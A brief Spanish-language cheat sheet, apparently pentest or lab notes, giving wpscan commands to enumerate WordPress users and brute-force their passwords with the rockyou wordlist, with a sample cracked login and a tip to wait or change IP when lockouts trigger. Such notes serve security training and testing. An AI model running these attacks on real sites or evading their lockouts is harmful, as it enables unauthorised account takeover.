# Wpscan — enumeración y fuerza bruta en WordPress

Comandos de wpscan contra instalaciones WordPress. La detección de la instalación está en `Gobuster.md`.

## 1. Enumerar usuarios

```
wpscan --url http://<IP>/wordpress -e u
```

- `-e u` → enumera los usuarios (autor del blog, enlaces `/author/<usuario>`).

## 2. Fuerza bruta de contraseñas

```
wpscan --url http://<IP>/wordpress -e u --passwords /usr/share/wordlists/rockyou.txt
```

Resultado típico:

```
usuario: dylan
contraseña: password1
```

> WordPress tiene límite de intentos: si lo bloquea, espera o cambia la IP.
